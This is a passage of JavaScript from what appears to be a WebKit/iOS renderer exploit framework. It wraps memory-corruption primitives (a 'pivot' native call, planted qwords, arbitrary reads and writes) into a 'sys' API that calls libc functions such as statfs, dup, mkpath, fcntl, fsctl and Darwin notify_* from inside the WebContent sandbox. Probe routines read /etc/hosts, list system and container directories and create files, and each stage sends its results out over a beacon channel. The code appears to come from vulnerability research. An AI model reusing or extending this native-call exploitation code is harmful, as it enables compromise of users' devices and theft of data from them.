        if (!isFinite(fd) || (fd | 0) !== fd || fd < 0)
          return { e: "fd" };
        opts = opts || {};
        var r = pivot("_fstatfs", BigInt(fd), h + 0x1000n, ABF,
                      statfsBufferPrep(null));
        if (r.e) return r;
        var d = parseChunkStatfs(opts.raw ? { raw: true } : null);
        if (!statfsDecodeOk(d)) return { e: "failed", fd: fd, n: r.n,
          note: "fstatfs wrote nothing (closed/bad fd or denied)" };
        d.fd = fd; d.n = r.n;
        return d;
      }),
      /* a mount-overview helper: statfs over the usual system mount points
         (or caller-supplied paths) deduped by f_mntonname */
      mounts: safe(function (paths, opts) {
        if (!SQ._statfs) return { e: "slot:_statfs" };
        var list = (paths && paths.length) ? paths :
          ["/", "/private/var", "/private/preboot",
           "/System/Cryptexes/OS", "/dev", "/private/tmp"];
        var arr = [], errs = [], seen = {}, i;
        for (i = 0; i < list.length; i++) {
          var p = String(list[i]);
          var d = sys.statfs(p, opts);
          if (d && !d.e) {
            var key = d.mntonname || p;
            if (!seen[key]) { seen[key] = 1; arr.push(d); }
          } else errs.push({ path: p, e: d && d.e ? d.e : "failed" });
        }
        return { count: arr.length, mounts: arr, errors: errs };
      }),
      dup: safe(function (fd) {
        if (!SQ._dup) return { e: "slot:_dup" };
        fd = Number(fd);
        if (!isFinite(fd) || (fd | 0) !== fd || fd < 0) return { e: "fd" };
        var st0 = sys.fstat64(fd);
        if (!st0 || st0.e) return { e: "fd", src: fd,
          note: "dup source fd is not open (pre fstat failed)" };
        var pre = presentFds();
        if (pre == null) return { e: "scan" };
        var r = pivot("_dup", BigInt(fd), 1n);
        if (r.e) return r;
        var post = presentFds();
        if (post == null) return { e: "scan" };
        var preSet = {}, i;
        for (i = 0; i < pre.length; i++) preSet[pre[i]] = 1;
        var diff = [];
        for (i = 0; i < post.length; i++)
          if (!preSet[post[i]]) diff.push(post[i]);
        if (!diff.length) return { e: "nofd", src: fd, n: r.n,
          note: "dup produced no new fd in 3..40 (bad fd or sandbox denial)" };
        var keep = diff[0], closed = [], k, cr;
        for (k = 1; k < diff.length; k++) {
          cr = pivot("_close", BigInt(diff[k]), 1n);
          delete OWNED[diff[k]];
          closed.push(diff[k]);
        }
        OWNED[keep] = 1;
        var st1 = sys.fstat64(keep);
        if (!st1 || st1.e || st1.ino !== st0.ino) {
          pivot("_close", BigInt(keep), 1n);
          delete OWNED[keep];
          return { e: "verify", src: fd, kept: keep, closed: closed,
                   st0: st0, st1: st1 };
        }
        return { fd: keep, fds: diff, nm: diff.length,
                 closed: closed.length, closedFds: closed, src: fd,
                 ino: st1.ino, size: st1.size, mode: st1.mode, n: r.n };
      }),
      mkpath: safe(function (path, mode) {
        if (!SQ._mkpath_np) return { e: "slot:_mkpath_np" };
        if (path == null) return { e: "path" };
        var p = String(path);
        if (!guard(p)) return { e: "guard", note: "mkpath is limited to the PluginKit container tmp" };
        if (mode === undefined || mode === null) mode = 0o755;
        if (typeof mode === "string") mode = parseInt(mode.replace(/^0o/, ""), 8);
        mode = Number(mode);
        if (!isFinite(mode) || mode <= 0) return { e: "x1zero",
          note: "a zero/negative mode store is dropped or a NaN double" };
        mode = (mode | 0) & 0o7777;
        if (mode <= 0) return { e: "x1zero" };
        var pb = encU8(p);
        if (pb.length > 500) return { e: "len" };
        var r = pivot("_mkpath_np", h + 0x200n, BigInt(mode), ABF,
                      function () { applyQ(stageQ(pb, 64)); });
        if (r.e) return r;
        var levels = [], m = /^(\/private\/var\/mobile\/Containers\/Data\/PluginKitPlugin\/[0-9A-Fa-f-]{36}\/tmp)(\/.*)?$/.exec(p);
        if (m) {
          var cur = m[1];
          var rest = (m[2] || "").split("/");
          for (var i = 0; i < rest.length; i++) {
            if (!rest[i]) continue;
            cur += "/" + rest[i];
            var st = sys.stat64(cur);
            if ((!st || st.e) && !/\/$/.test(cur)) {
              var st2 = sys.stat64(cur + "/");
              if (st2 && !st2.e) st = st2;
            }
            levels.push({ path: cur, ok: !!(st && !st.e),
                          mode: st && !st.e ? st.mode : null,
                          ino: st && !st.e ? st.ino : null });
          }
        }
        var sa = sys.stat64(p);
        if ((!sa || sa.e) && !/\/$/.test(p)) {
          var sa2 = sys.stat64(p + "/");
          if (sa2 && !sa2.e) sa = sa2;
        }
        var after = (sa && !sa.e) ? sa : null;
        return { kind: "mkpath", path: p,
                 mode: "0o" + mode.toString(8), n: r.n,
                 ok: !!after, after: after, levels: levels,
                 note: "return discarded by site N; verified via stat64 per level" };
      }),
      /* ---- nc127 stretch: Darwin notification channel -------------------
         Targets are live-measured (target:null runtime gate).  If the four
         slots fail the gate the methods return {e:'slot:_notify_*'} and
         never call.  register_check/get_state use our chunk out-params; a
         surviving sentinel = the call wrote nothing (denial/error). */
      notifyRegisterCheck: safe(function (name) {
        if (!SQ._notify_register_check) return { e: "slot:_notify_register_check" };
        name = String(name == null ? "" : name);
        if (!name.length || name.indexOf("\0") >= 0) return { e: "name" };
        var b = encU8(name);
        if (b.length > 500) return { e: "len" };
        var r = pivot("_notify_register_check", h + 0x200n, h + 0x180n, ABF,
                      function () { applyQ(stageQ(b, 64)); C[48] = mkf(NSENT); });
        if (r.e) return r;
        var q = (typeof C[48] === "number") ? bits(C[48]) : null;
        var lo = (q == null) ? null : Number(q & 0xffffffffn);
        if (lo == null || lo === Number(NSENT32))
          return { ok: false, e: "failed", name: name, n: r.n,
                   note: "register_check wrote no token (sandbox/notification-center denial or bad name)" };
        var tok = (lo >= 0x80000000) ? lo - 0x100000000 : lo;
        return { ok: true, name: name, token: tok,
                 tokenHex: "0x" + (lo >>> 0).toString(16), n: r.n };
      }),
      notifySetState: safe(function (token, state) {
        if (!SQ._notify_set_state) return { e: "slot:_notify_set_state" };
        token = Number(token);
        if (!isFinite(token) || (token | 0) !== token || token === 0)
          return { e: token === 0 ? "x0zero" : "token",
                   note: "a zero x0 store is dropped by the primitives" };
        var st;
        try { st = BigInt(state); } catch (e) { return { e: "state" }; }
        if (st <= 0n) return { e: "x1zero",
          note: "notify_set_state with state 0 (or negative) is unreachable: a zero x1 store is dropped" };
        var r = pivot("_notify_set_state", BigInt(token), st);
        if (r.e) return r;
        return { ok: true, attempted: true, token: token,
                 stateHex: "0x" + st.toString(16),
                 state: (st <= 9007199254740991n) ? Number(st) : st.toString(),
                 n: r.n,
                 note: "int return discarded by site N; verify with notifyGetState" };
      }),
      notifyGetState: safe(function (token) {
        if (!SQ._notify_get_state) return { e: "slot:_notify_get_state" };
        token = Number(token);
        if (!isFinite(token) || (token | 0) !== token || token === 0)
          return { e: token === 0 ? "x0zero" : "token" };
        var r = pivot("_notify_get_state", BigInt(token), h + 0x180n, ABF,
                      function () { C[48] = mkf(NSENT); });
        if (r.e) return r;
        var q = (typeof C[48] === "number") ? bits(C[48]) : null;
        if (q == null || q === NSENT)
          return { ok: false, e: "failed", token: token, n: r.n,
                   note: "notify_get_state wrote no state (invalid token or denied)" };
        return { ok: true, token: token,
                 state: (q <= 9007199254740991n) ? Number(q) : q.toString(),
                 stateHex: "0x" + q.toString(16), n: r.n };
      }),
      notifyPost: safe(function (name) {
        if (!SQ._notify_post) return { e: "slot:_notify_post" };
        name = String(name == null ? "" : name);
        if (!name.length || name.indexOf("\0") >= 0) return { e: "name" };
        var b = encU8(name);
        if (b.length > 500) return { e: "len" };
        var r = pivot("_notify_post", h + 0x200n, 1n, ABF,
                      function () { applyQ(stageQ(b, 64)); });
        if (r.e) return r;
        return { ok: true, posted: name, n: r.n,
                 note: "int return discarded by site N; the sandbox allowlist decides (denial is silent)" };
      }),
      /* ---- nc129 (RESEARCH.md): fd-control cells ------------------------------
         _fcntl/_fsync/_fsctl are SIDE-EFFECT-ONLY calls: site N discards the
         int return, so no flag/errno is readable.  The command set is what
         x2 = 1 (the rung pin) can express: F_SETFD arg 1, F_RDAHEAD and
         F_NOCACHE.  F_DUPFD (cmd 0) is a dropped zero store and F_GETPATH
         needs a buffer in x2 -- both unreachable.  _fsctl is the PATH-based
         syscall (there is a separate _ffsctl): x2 = data and x3 = options are
         not ours, so only requests that ignore both are allowed.  OWNED
         fds only for fd arguments, like close/read/write (RESEARCH.md §4.4.2
         2.11).  fchown stays out: the gid is x2. */
      fcntl: safe(function (fd, cmd, arg) {
        if (!SQ._fcntl) return { e: "slot:_fcntl" };
        fd = Number(fd);
        if (!isFinite(fd) || (fd | 0) !== fd || fd < 0) return { e: "fd" };
        if (!OWNED[fd]) return { e: "fd",
          note: "fcntl refuses descriptors this API did not open" };
        cmd = Number(cmd);
        if (!FCNTL_CMDS[cmd]) return { e: "cmd", supported: [2, 45, 48],
          note: "x2 is pinned to 1: only F_SETFD (arg 1), F_RDAHEAD and " +
                "F_NOCACHE are expressible (F_DUPFD needs cmd 0, F_GETPATH " +
                "a buffer in x2)" };
        var a = (arg === undefined || arg === null) ? 1 : Number(arg);
        if (a !== 1) return { e: "arg", arg: a,
          note: "x2 is the rung's pinned 1: only arg 1 is expressible" };
        var r = pivot("_fcntl", BigInt(fd), BigInt(cmd));
        if (r.e) return r;
        return { kind: "fcntl", fd: fd, cmd: cmd, cmdName: FCNTL_CMDS[cmd],
                 arg: 1, n: r.n, attempted: true,
                 note: "int return discarded by site N: the resulting fd " +
                       "flags are not readable through this channel" };
      }),
      fsync: safe(function (fd) {
        if (!SQ._fsync) return { e: "slot:_fsync" };
        fd = Number(fd);
        if (!isFinite(fd) || (fd | 0) !== fd || fd < 0) return { e: "fd" };
        if (!OWNED[fd]) return { e: "fd",
          note: "fsync refuses descriptors this API did not open" };
        var r = pivot("_fsync", BigInt(fd), 1n);
        if (r.e) return r;
        return { kind: "fsync", fd: fd, n: r.n, attempted: true,
                 note: "int return discarded by site N; verify durability " +
                       "indirectly (writev, then a stable fstat size)" };
      }),
      fsctl: safe(function (path, req) {
        if (!SQ._fsctl) return { e: "slot:_fsctl" };
        if (path == null) return { e: "path" };
        var p = String(path);
        if (!guard(p)) return { e: "guard",
          note: "fsctl is limited to the PluginKit container tmp" };
        req = Number(req);
        if (!FSCTL_REQS[req]) return { e: "req", supported: [45, 48, 51],
          note: "x2 (data) is the rung's pinned 1 and x3 (options) is the " +
                "callee qword: only requests that ignore both are allowed" };
        var pb = encU8(p);
        if (!pb.length || pb.length > 500) return { e: "len" };
        var r = pivot("_fsctl", h + 0x200n, BigInt(req), ABF,
                      function () { applyQ(stageQ(pb, 64)); });
        if (r.e) return r;
        return { kind: "fsctl", path: p, req: req, reqName: FSCTL_REQS[req],
                 n: r.n, attempted: true,
                 note: "int return discarded by site N; the sandbox decides " +
                       "(SYS_fsctl is not in the WebContent allow list)" };
      })
    };
    /* the shared stat/lstat body: direct <=15 B, else the PIVOT shape -- the
       site-N callee is the pivot, *(ut+0) is the slot qword, *(ut+8) is the
       STAGED path address (the 15-byte header cannot hold it).  The sentinel
       pre-fill rides T2 (the fresh() fill wipes anything written earlier --
       RESEARCH.md §4.4.2 2.1). */
    function statVia(fn, path) {
      var b = encU8(path), i;
      for (i = 0; i < 18; i++) T2[i] = mkf(SENT);
      var r;
      if (b.length <= 15) {
        r = direct(fn, path, B);
        if (r.e) return r;
      } else {
        if (!SQ.pivot) return { e: "slot:pivot" };
        var f = fresh(ABF, function () { applyQ(stageQ(b, 64)); });
        if (!f) return { e: "plant" };
        T[4] = mkf(PVT_Q);
        if (R(Q + 0x20n) !== PVT_Q) return { e: "tab" };
        if (!V(f.u + 0x10n, B) || !V(f.u + 0x00n, SQ[fn]) ||
            !V(f.u + 0x08n, h + 0x200n)) return { e: "plant" };
        try { f.t.next(); } catch (x) {}
      }
      var d = decodeStat();
      return d || { e: "absent", note: "the sentinel survived: the path does not exist (or the call failed)" };
    }
    function mutate(kind, path, mode) {
      if (!guard(path)) return { e: "guard", note: "destructive ops are limited to the PluginKit container tmp (/private/var/mobile/Containers/Data/PluginKitPlugin/<UUID>/tmp/...)" };
      if (!SQ["_" + kind]) return { e: "slot:_" + kind };
      var before = sys.stat64(path);
      var b = encU8(path);
      var f = fresh(ABF);
      if (!f) return { e: "plant" };
      applyQ(stageQ(b, 64));
      /* the PIVOT shape (the staged path, like probe): the site-N callee
         is the pivot, *(ut+0) is the mutator's slot qword, *(ut+8) is the
         staged address; x1 = the mode for mkdir/chmod, else 0 */
      T[4] = mkf(PVT_Q);
      if (R(Q + 0x20n) !== PVT_Q) return { e: "tab" };
      var c = R(f.u + 0x28n) & 0xffffffffn;
      /* unlink/rmdir ignore x1 -- but a ZERO x1 store is dropped
         (write64Any, prims 77-79), so the plant cannot land: pass a
         NONZERO DUMMY the kernel ignores (1n) -- the semantic argument is
         the staged path (x0), not x1 (RESEARCH.md §4.4.2 2.2) */
      var x1 = (kind === "mkdir" || kind === "chmod") ? BigInt(mode) : 1n;
      if (!V(f.u + 0x10n, x1) || !V(f.u + 0x00n, SQ["_" + kind]) ||
          !V(f.u + 0x08n, h + 0x200n)) return { e: "plant" };
      try { f.t.next(); } catch (x) {}
      var after = sys.stat64(path);
      return { kind: kind, before: before && !before.e ? before : null,
               after: after && !after.e ? after : null,
               ok: kind === "unlink" || kind === "rmdir"
                 ? !!(before && !before.e) && (!after || !!after.e)
                 : !!(after && !after.e) };
    }
    window.sys = sys;
    window.NCSYS = sys;              /* the alias the eval users type */
    sys.notify = { post: sys.notifyPost,
                   registerCheck: sys.notifyRegisterCheck,
                   getState: sys.notifyGetState,
                   setState: sys.notifySetState };
    return true;
  }

  /* ---- nc126: live readdir probe (P0 gate -> P1 dry fd=-1 -> P2 list) ---
     Called by the ?rdtest=1 row hook and by the standalone eval probe.
     log(tag, value) receives each stage BEFORE the next native call so a
     renderer death mid-stage leaves the previous stage on the wire. */
  function readdirLive(log, opts) {
    opts = opts || {};
    function lg(tag, val) {
      if (typeof log !== "function") return;
      var s;
      try { s = (typeof val === "string") ? val : JSON.stringify(val); }
      catch (e) { s = String(val); }
      try { log(tag, s); } catch (e) {}
    }
    var out = {}, sys = window.sys;
    if (!sys) { out.e = "nosys"; lg("error", out); return out; }
    var g = sys.gate("_readdir");
    out.p0 = g; lg("p0", g);
    if (!g || g.ok !== true) { out.stop = "gate"; lg("stop", { stop: "gate" }); return out; }
    var dry = sys.readdirFd(-1);
    out.p1 = dry; lg("p1", dry);
    if (!dry || dry.e) { out.stop = "dry"; lg("stop", { stop: "dry" }); return out; }
    var cands = [];
    function add(p) { p = p && String(p); if (p && cands.indexOf(p) < 0) cands.push(p); }
    if (opts.dir) add(opts.dir);
    try { var tmp = sys.status().tmp; if (tmp) add(tmp); } catch (e) {}
    try { var cw = sys.getcwd(); if (typeof cw === "string") add(cw); } catch (e) {}
    add("/etc"); add("/private/tmp");
    var tried = [], chosen = null, i;
    for (i = 0; i < cands.length && !chosen; i++) {
      var p = cands[i];
      var od = sys.opendir(p);
      var rec = { path: p.length > 80 ? p.slice(0, 77) + "..." : p,
                  e: od && od.e ? od.e : null,
                  fd: od && !od.e ? od.fd : null };
      if (od && !od.e && od.path !== p) rec.path_used = od.path;
      tried.push(rec);
      lg("p2_open", rec);
      if (od && !od.e) chosen = { path: od.path, od: od };
    }
    out.tried = tried;
    if (!chosen) { out.p2 = { e: "nodir", tried: tried }; lg("p2", out.p2); return out; }
    var path = chosen.path, handle = chosen.od;
    var entries = [], batches = 0, done = false, gap = 0, lastR = null;
    var maxB = Math.min(Math.max(1, (opts.maxBatches | 0) || 8), 64);
    while (!done && batches < maxB) {
      var r = sys.readdir(handle.id, { dot: false });
      if (r.e) { out.p2 = { e: "readdir", why: r }; lg("p2", out.p2); break; }
      batches++;
      if (r.gap) gap = 1;
      for (var j = 0; j < r.entries.length; j++) entries.push(r.entries[j]);
      lastR = r;
      done = !!r.done;
      if (!done && r.count === 0 && r.raw === 0) break;
    }
    try { sys.closedir(handle.id); } catch (e) {}
    var cut = entries.slice(0, opts.maxEntries || 64);
    out.p2 = { path: path, batches: batches, done: done, gap: gap,
               count: entries.length, k: lastR ? lastR.k : null,
               lastSize: lastR ? lastR.size : null,
               lastBasep: lastR ? lastR.basep : null,
               entries: cut };
    lg("p2", { path: path, batches: batches, done: done, gap: gap,
               count: entries.length, k: lastR ? lastR.k : null,
               size: lastR ? lastR.size : null,
               names: cut.slice(0, 32).map(function (e) { return e.name; }) });
    var ver = [], ncheck = Math.min(cut.length, opts.maxVerify || 8);
    for (var m = 0; m < ncheck; m++) {
      var e = cut[m];
      var child = path.replace(/\/+$/, "") + "/" + e.name;
      var cs = null;
      try { cs = sys.lstat64 ? sys.lstat64(child) : sys.stat64(child); } catch (x) {}
      if ((!cs || cs.e) && e.type === "dir") {
        try { cs = sys.stat64(child + "/"); } catch (x) {}
      }
      var mode = (cs && !cs.e)
        ? parseInt(String(cs.mode || "0").replace(/^0o/, ""), 8) : 0;
      var fmt = mode & 0o170000;
      var tmap = fmt === 0o040000 ? "dir" : fmt === 0o100000 ? "file" :
                 fmt === 0o120000 ? "link" : fmt === 0o020000 ? "chr" :
                 fmt === 0o060000 ? "blk" : fmt === 0o140000 ? "sock" :
                 fmt === 0o010000 ? "fifo" : "unknown";
      var okino = !!(cs && !cs.e && cs.ino === e.ino);
      var oktype = !!(cs && !cs.e) && (e.type === "unknown" || e.type === tmap);
      ver.push({ name: e.name.length > 40 ? e.name.slice(0, 37) + "..." : e.name,
                 len: e.name.length,
                 dtype: e.type, dino: e.ino, reclen: e.reclen,
                 stat_ino: cs && !cs.e ? cs.ino : null,
                 stat_mode: cs && !cs.e ? cs.mode : null,
                 stat_size: cs && !cs.e ? cs.size : null,
                 match: okino && oktype });
    }
    out.verify = ver;
    lg("p2_ver", { checked: ver.length,
                   match: ver.filter(function (x) { return x.match; }).length,
                   items: ver });
    lg("p3", { done: done, count: entries.length, gap: gap });
    return out;
  }

  /* ---- nc127: live statfs/fstatfs + dup + mkpath + notify probe --------
     Called by the ?sftest=1 row hook (inside the /pl/arr burst, before
     /pl/sum and /pl/done) and by native-call/statfs_probe.js.  Every stage
     beacons BEFORE the next native call; bounded work, no loops over big
     dirs, all opened fds closed before return. */
  function sftestLive(log, opts) {
    opts = opts || {};
    function lg(tag, val) {
      if (typeof log !== "function") return;
      var s;
      try { s = (typeof val === "string") ? val : JSON.stringify(val); }
      catch (e) { s = null; }
      if (typeof s !== "string") s = String(val);
      if (s.length > 1600) s = s.slice(0, 1597) + "...";
      try { log(tag, s); } catch (e) {}
    }
    var out = {}, sys = window.sys;
    if (!sys) { out.e = "nosys"; lg("error", out); return out; }
    function cut(s, n) {
      s = String(s == null ? "" : s);
      return s.length > n ? s.slice(0, n - 3) + "..." : s;
    }
    function compact(d) {
      if (!d || d.e) return d;
      return { path: d.path || null, fd: d.fd,
               fstypename: d.fstypename, mntonname: cut(d.mntonname, 80),
               mntfromname: cut(d.mntfromname, 80),
               bsize: d.bsize, iosize: d.iosize,
               blocks: d.blocks, bfree: d.bfree, bavail: d.bavail,
               files: d.files, ffree: d.ffree,
               fsid: d.fsid, fsidHex: d.fsidHex,
               owner: d.owner, type: d.type,
               flags: d.flags, flagsHex: d.flagsHex,
               flagsList: d.flagsList, fssubtype: d.fssubtype,
               flagsExt: d.flagsExt, n: d.n };
    }
    /* P0: gate every new cell (fail-closed; notify targets are measured) */
    var names = ["_statfs", "_fstatfs", "_dup", "_mkpath_np",
                 "_notify_post", "_notify_register_check",
                 "_notify_get_state", "_notify_set_state"];
    var gates = {}, gi;
    for (gi = 0; gi < names.length; gi++) {
      var gg = sys.gate(names[gi]);
      gates[names[gi]] = gg && gg.e ? gg : {
        ok: gg.ok, slot: gg.slot, target: gg.target, mode: gg.mode,
        qword: gg.qword, masked: gg.masked, measured: gg.measured,
        want: gg.want, inSys: gg.inSys
      };
    }
    out.p0 = gates; lg("p0", gates);
    /* P1: statfs over the mount points + one absent path (fail-closed) */
    var paths = ["/", "/private/var", "/System/Cryptexes/OS",
                 "/private/preboot", "/dev", "/private/tmp", "/tmp"];
    var sfs = [], si;
    for (si = 0; si < paths.length; si++) {
      var td = sys.statfs(paths[si]);
      var tc = compact(td);
      sfs.push(tc);
      lg("statfs_" + si, tc);
    }
    var tmiss = sys.statfs("/nc127-absent-path");
    lg("statfs_missing", tmiss);
    out.statfs = sfs;
    /* mount overview helper (dedup by f_mntonname) */
    var mo = sys.mounts();
    lg("mounts", { count: mo.count, errors: mo.errors,
                   mntons: (mo.mounts || []).map(function (x) { return x.mntonname; }) });
    out.mounts = mo.count;
    /* open a directory handle for fstatfs + dup-dir readdir */
    var od = null, odTry = ["/", "/etc/"];
    for (si = 0; si < odTry.length && !od; si++) {
      var o1 = sys.opendir(odTry[si]);
      if (o1 && !o1.e) od = o1;
      else lg("open_dir_try_" + si, o1);
    }
    if (od) {
      var fsf = sys.fstatfs(od.fd);
      lg("fstatfs_dir", compact(fsf));
      out.fstatfs = compact(fsf);
    } else { lg("fstatfs_dir", { e: "nodir" }); }
    /* P2: dup on /etc/hosts (pre/post fd diff, stat verify, close) */
    var op = sys.open("/etc/hosts", 0x1000000);
    if (op && !op.e) {
      var s0 = sys.fstat64(op.fd);
      var du = sys.dup(op.fd);
      var s1 = du && !du.e ? sys.fstat64(du.fd) : null;
      var duOut = { open: op.fd, dup: du && !du.e ? du.fd : null,
                    nm: du && du.nm, closed: du && du.closed,
                    fds: du && du.fds, e: du && du.e || null,
                    src_ino: s0 && !s0.e ? s0.ino : null,
                    dup_ino: s1 && !s1.e ? s1.ino : null,
                    src_size: s0 && !s0.e ? s0.size : null,
                    dup_size: s1 && !s1.e ? s1.size : null };
      if (du && !du.e) {
        var cl1 = sys.close(du.fd);
        var s2 = sys.fstat64(op.fd);
        duOut.closed_dup = cl1 && cl1.closed === true;
        duOut.src_alive = !!(s2 && !s2.e);
      }
      lg("dup_file", duOut);
      out.dupFile = duOut;
      sys.close(op.fd);
    } else {
      lg("dup_file", { e: "open", why: op });
    }
    /* P2b: dup the directory fd and run one readdir batch on it */
    if (od) {
      var dd = sys.dup(od.fd);
      var dOut = { src: od.fd, dup: dd && !dd.e ? dd.fd : null,
                   nm: dd && dd.nm, closed: dd && dd.closed,
                   e: dd && dd.e || null };
      if (dd && !dd.e) {
        var rb = sys.readdirFd(dd.fd);
        dOut.batch = rb && !rb.e ? { count: rb.count, raw: rb.raw,
          done: rb.done, size: rb.size,
          names: (rb.entries || []).slice(0, 12).map(function (x) { return x.name; }) } : rb;
        var cld = sys.close(dd.fd);
        dOut.closed_dup = cld && cld.closed === true;
      }
      lg("dup_dir", dOut);
      out.dupDir = dOut;
    }
    /* P3: discover a writable PluginKit tmp (candidates + parent listing) */
    var tmps = [], tmpSeen = {};
    function addTmp(p) {
      p = p && String(p);
      if (p && !tmpSeen[p]) { tmpSeen[p] = 1; tmps.push(p); }
    }
    if (opts.tmp) addTmp(opts.tmp);
    try { var tsx = sys.status(); if (tsx && tsx.tmp) addTmp(tsx.tmp); } catch (e1) {}
    var parent = "/private/var/mobile/Containers/Data/PluginKitPlugin";
    var pl = sys.listdir(parent, { maxBatches: 2 });
    if (pl && pl.e) pl = sys.listdir(parent + "/", { maxBatches: 2 });
    lg("tmp_parent", pl && !pl.e ? { count: pl.count,
          names: (pl.entries || []).slice(0, 8).map(function (x) { return x.name; }) } : pl);
    if (pl && !pl.e) {
      for (si = 0; si < pl.entries.length && si < 8; si++) {
        var cand = parent + "/" + pl.entries[si].name + "/tmp";
        var cst = sys.stat64(cand);
        if ((!cst || cst.e)) cst = sys.stat64(cand + "/");
        if (cst && !cst.e) {
          var cm = parseInt(String(cst.mode || "0").replace(/^0o/, ""), 8);
          if ((cm & 0o170000) === 0o040000) addTmp(cand);
        }
      }
    }
    var tmp = tmps.length ? tmps[0] : null;
    lg("tmp_pick", { tmp: tmp, candidates: tmps.length });
    out.tmp = tmp;
    if (tmp) {
      var stfs = compact(sys.statfs(tmp));
      lg("statfs_tmp", stfs);
      out.statfsTmp = stfs;
      /* P3a: write through dup, read back through the other description */
      var fp = tmp + "/ncsfdup";
      var of = sys.open(fp, 0x1000601, { create: 1 });
      var wOut = { path: fp, open: of && !of.e ? of.fd : null,
                   e: of && of.e || null };
      if (of && !of.e) {
        var ffs = sys.fstatfs(of.fd);
        wOut.fstatfs = ffs && !ffs.e ? { fstypename: ffs.fstypename,
          mntonname: ffs.mntonname, mntfromname: ffs.mntfromname,
          fsidHex: ffs.fsidHex } : ffs;
        var w1 = sys.writev(of.fd, "A");
        var df = sys.dup(of.fd);
        wOut.dup = df && !df.e ? df.fd : null;
        wOut.w1 = w1 && !w1.e ? w1.wrote : w1;
        if (df && !df.e) {
          var w2 = sys.writev(df.fd, "B");
          wOut.w2 = w2 && !w2.e ? w2.wrote : w2;
          var sf0 = sys.fstat64(of.fd), sf1 = sys.fstat64(df.fd);
          wOut.stat0 = sf0 && !sf0.e ? { ino: sf0.ino, size: sf0.size, mode: sf0.mode } : sf0;
          wOut.stat1 = sf1 && !sf1.e ? { ino: sf1.ino, size: sf1.size, mode: sf1.mode } : sf1;
          sys.close(df.fd);
        }
        sys.close(of.fd);
        var ob = sys.open(fp, 0x1000000);
        if (ob && !ob.e) {
          var rr = sys.read(ob.fd, 2);
          wOut.read = rr && !rr.e ? { hex: rr.hex, bytes: rr.bytes, offs: rr.offs } : rr;
          sys.close(ob.fd);
        } else wOut.read = { e: ob && ob.e || "denied", why: ob };
      }
      lg("dup_write_read", wOut);
      out.dupWrite = wOut;
      /* P3b: mkpath nested dirs + stat modes at every level */
      var mp = tmp + "/nca/ncb/ncc";
      var mk = sys.mkpath(mp, 0o755);
      var mkOut = mk && !mk.e ? {
        ok: mk.ok, mode: mk.mode, n: mk.n, path: mk.path,
        after: mk.after ? { ino: mk.after.ino, mode: mk.after.mode, size: mk.after.size } : null,
        levels: (mk.levels || []).map(function (x) {
          return { path: cut(x.path, 60), ok: x.ok, mode: x.mode, ino: x.ino };
        })
      } : mk;
      lg("mkpath", mkOut);
      out.mkpath = mkOut;
      /* P3c: can a file be created inside the mkpath-created parent ncb? */
      var cp = tmp + "/nca/ncb/ncf";
      var co = sys.open(cp, 0x1000601, { create: 1 });
      var cOut = { path: cut(cp, 80), e: co && co.e || null,
                   fd: co && !co.e ? co.fd : null };
      if (co && !co.e) {
        var cs = sys.fstat64(co.fd);
        cOut.stat = cs && !cs.e ? { ino: cs.ino, size: cs.size,
                                    mode: cs.mode } : cs;
        var cc = sys.close(co.fd);
        cOut.closed = cc && cc.closed === true;
      }
      lg("mkpath_child_open", cOut);
      out.mkpathChild = cOut;
    }
    /* P4: Darwin notification channel (register_check -> state roundtrip -> post) */
    var nOut = {};
    var rcn = sys.notifyRegisterCheck("AppleLanguagePreferencesChangedNotification");
    nOut.register = rcn;
    lg("notify_register", rcn);
    if (rcn && rcn.ok) {
      var st1r = sys.notifySetState(rcn.token, 1);
      nOut.set1 = st1r;
      lg("notify_set1", st1r);
      var gs1 = sys.notifyGetState(rcn.token);
      nOut.get1 = gs1;
      lg("notify_get1", gs1);
      var st2r = sys.notifySetState(rcn.token, 0x1234);
      nOut.set2 = st2r;
      var gs2 = sys.notifyGetState(rcn.token);
      nOut.get2 = gs2;
      lg("notify_get2", gs2);
    }
    var pst = sys.notifyPost("AppleLanguagePreferencesChangedNotification");
    nOut.post = pst;
    lg("notify_post", pst);
    out.notify = nOut;
    if (od) {
      var cd = sys.closedir(od.id);
      lg("closedir", cd);
    }
    lg("done", { tmp: tmp, fstatfs: !!out.fstatfs,
                 dupFile: !!(out.dupFile && out.dupFile.dup),
                 dupDir: !!(out.dupDir && out.dupDir.batch),
                 mkpathOk: !!(out.mkpath && out.mkpath.ok),
                 notifyReg: !!(out.notify && out.notify.register && out.notify.register.ok) });
    return out;
  }

  /* ---- nc128: RESEARCH.md _umask + mkdir mode, RESEARCH.md _symlink live probe ------
     Called by the ?oe16=1 row hook (inside the /pl/arr burst, before nc/sum
     and nc/done) and exposed as window.__nc.oe16Live for the eval channel.
     Every stage beacons BEFORE the next native call, so a renderer death
     leaves the last result on the wire.  Bounded and fixed-order:
       2 mkdir + 2 O_CREAT (baseline, then after umask 0o077),
       2 mkpath (one per mask, per-level modes = the mkdir cross-check),
       the umask(0) refusal, 1 symlink + its lstat/stat/readlink verify.
     Created nodes cannot be unlinked (the sandbox denies it), so the
     residue is named oe16* and listed in the report.  The mask is process-
     global: the probe finishes by setting 0o022 and says so (the inherited
     mask is unreadable -- _umask returns the old one, which site N drops). */
  function oe16Live(log, opts) {
    opts = opts || {};
    function lg(tag, val) {
      if (typeof log !== "function") return;
      var s;
      try { s = (typeof val === "string") ? val : JSON.stringify(val); }
      catch (e) { s = null; }
      if (typeof s !== "string") s = String(val);
      if (s.length > 1600) s = s.slice(0, 1597) + "...";
      try { log(tag, s); } catch (e) {}
    }
    var out = {}, sys = window.sys;
    if (!sys) { out.e = "nosys"; lg("error", out); return out; }
    function cut(s, n) {
      s = String(s == null ? "" : s);
      return s.length > n ? s.slice(0, n - 3) + "..." : s;
    }
    function modeOf(st) {
      if (!st || st.e || !st.mode) return null;
      var m = parseInt(String(st.mode).replace(/^0o/, ""), 8);
      return isFinite(m) ? "0o" + (m & 0o7777).toString(8) : null;
    }
    /* P0: gate every cell this probe touches (fail-closed; the methods
       refuse {e:'slot:_x'} on a failed gate and never call) */
    var names = ["_umask", "_symlink", "_mkdir", "_mkpath_np", "_open",
                 "_stat64", "_lstat64", "_fstat64", "_readlink"];
    var gates = {}, gi;
    for (gi = 0; gi < names.length; gi++) {
      var gg = sys.gate(names[gi]);
      gates[names[gi]] = (gg && gg.e) ? gg : {
        ok: gg.ok, slot: gg.slot, target: gg.target, mode: gg.mode,
        qword: gg.qword, masked: gg.masked, measured: gg.measured,
        want: gg.want, inSys: gg.inSys };
    }
    out.p0 = gates;
    lg("p0", gates);
    var gUm = !!(gates._umask && gates._umask.ok);
